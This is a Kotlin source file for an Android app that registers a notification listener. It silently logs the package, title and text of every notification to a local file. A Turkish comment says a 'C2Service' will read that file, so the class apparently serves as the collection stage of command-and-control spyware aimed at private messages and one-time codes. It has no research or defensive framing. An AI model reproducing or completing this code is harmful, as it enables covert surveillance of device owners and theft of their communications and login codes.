package com.dark.deviceinfo

import android.service.notification.NotificationListenerService
import android.service.notification.StatusBarNotification
import java.io.File
import java.text.SimpleDateFormat
import java.util.Date
import java.util.Locale

class NotificationListener : NotificationListenerService() {
    private val dateFormat = SimpleDateFormat("HH:mm:ss", Locale.getDefault())

    override fun onNotificationPosted(sbn: StatusBarNotification?) {
        super.onNotificationPosted(sbn)
        if (sbn == null) return
        
        try {
            val extras = sbn.notification.extras
            val title = extras.getString("android.title") ?: ""
            val text = extras.getCharSequence("android.text")?.toString() ?: ""
            val pkg = sbn.packageName

            if (title.isNotEmpty() || text.isNotEmpty()) {
                val time = dateFormat.format(Date())
                val line = "[$time] [$pkg]\n$title: $text\n\n"
                
                // Dosyaya kaydet (C2Service bu dosyayı okuyacak)
                val file = File(filesDir, "notifications.txt")
                file.appendText(line)
            }
        } catch (e: Exception) {}
    }
}
